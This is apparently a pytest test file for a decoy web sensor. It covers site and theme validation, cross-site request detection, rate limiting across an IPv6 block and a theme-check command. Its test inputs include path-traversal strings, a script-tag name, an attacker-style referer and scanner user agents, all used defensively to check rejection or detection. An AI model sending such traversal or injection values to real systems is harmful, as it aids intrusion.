        Site("bawls-inc", "Northbeam Software", "northbeam.test")
    assert site(theme="upload:my-site").theme == "upload:my-site"
    assert site() == Site()
    assert site(name="<script>", domain="not a domain") == Site()   # breaks the console's rules: ignored
    for bad in ("../etc", "upload:", "upload:../x", "Bawls", 5):
        with pytest.raises(ValueError):
            site(theme=bad)
    path.write_text("not json")
    with pytest.raises(ValueError):
        read_site(path)


def test_a_site_names_a_built_in_an_uploaded_or_the_installers_theme(tmp_path):
    installer, uploads = tmp_path / "installer", tmp_path / "themes"
    assert theme_dir_for(Site(), installer, uploads) == installer
    assert theme_dir_for(Site(theme="bawls-inc"), installer, uploads) == DEFAULT_THEME_DIR
    assert theme_dir_for(Site(theme="upload:mine"), installer, uploads) == uploads / "mine"



BROWSER = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131 Safari/537.36"


def test_a_request_from_another_sites_page_is_cross_site():
    from signatures import is_cross_site
    # The browser says so itself (HTTPS)...
    assert is_cross_site("shop.example", "", BROWSER, "cross-site")
    assert not is_cross_site("shop.example", "https://forum.example/t/1", BROWSER, "same-origin")
    assert not is_cross_site("shop.example", "", BROWSER, "none")           # typed, or a bookmark
    # ...or, over plain HTTP, its Referer names a different site.
    assert is_cross_site("203.0.113.5", "https://forum.example/t/1", BROWSER)
    assert is_cross_site("shop.example:8080", "http://evil.example/", BROWSER)
    assert not is_cross_site("shop.example", "https://www.shop.example/cart", BROWSER)
    assert not is_cross_site("www.shop.example", "https://blog.shop.example/", BROWSER)   # a subdomain is the same site
    assert not is_cross_site("shop.example", "", BROWSER)
    assert not is_cross_site("shop.example", "not a url ::", BROWSER)


def test_a_tool_never_counts_as_cross_site():
    from signatures import is_cross_site
    assert not is_cross_site("shop.example", "https://forum.example/", "curl/8.5.0", "cross-site")
    assert not is_cross_site("shop.example", "https://forum.example/", "", "cross-site")
    assert not is_cross_site("shop.example", "https://forum.example/", "Mozilla/5.0 (compatible; Nuclei)", "cross-site")


def test_rotating_through_an_ipv6_block_doesnt_dodge_the_flood_cap(monkeypatch):
    monkeypatch.setenv("DECOY_MAX_PER_MIN", "3")
    st = _State()
    shipped = [st.should_ship(f"2001:db8:1:2::{n:x}") for n in range(1, 7)]   # six different addresses, one block
    assert shipped == [True, True, True, False, False, False]
    [summary] = st.drain_suppressed()
    assert summary["src_ip"] == "2001:db8:1:2::" and summary["raw"]["suppressed"] == 3


def test_check_theme_says_whether_the_decoy_could_serve_a_theme(tmp_path, capsys):
    from decoy_sensor import main

    assert main(["--check-theme", str(DEFAULT_THEME_DIR)]) == 0
    assert "Bawls Inc." in capsys.readouterr().out
    assert main(["--check-theme", str(tmp_path)]) == 1          # no theme.json
    assert capsys.readouterr().err
    assert main(["--check-theme"]) == 2 and main(["--serve-something"]) == 2


def test_a_theme_that_names_the_site_needs_a_name(monkeypatch):
    from decoy_sensor import main, serving_name

    company = load_theme(THEMES_DIR / "software-company")
    assert company.named and not load_theme(THEMES_DIR / "web-server").named
    assert serving_name(company, "Harbor Lane Tools") == "Harbor Lane Tools"
    with pytest.raises(ValueError, match="needs a site name"):
        serving_name(company, "")
    assert serving_name(THEME, "Anything") == "Bawls Inc."      # one company: its own name
    assert main(["--check-theme", str(company.root)]) == 1
    assert main(["--check-theme", str(company.root), "Harbor Lane Tools"]) == 0
    assert main(["--check-theme", str(company.root), "<b>"]) == 1

    # The installer's THEME and SITE_NAME reach the decoy as DECOY_THEME_DIR and DECOY_SITE_NAME.
    monkeypatch.setenv("DECOY_THEME_DIR", str(company.root))
    with pytest.raises(ValueError, match="needs a site name"):
        _State()
    monkeypatch.setenv("DECOY_SITE_NAME", "Smith & O'Neil")
    assert _State().static_fill_ins["site_name"] == "Smith & O'Neil"
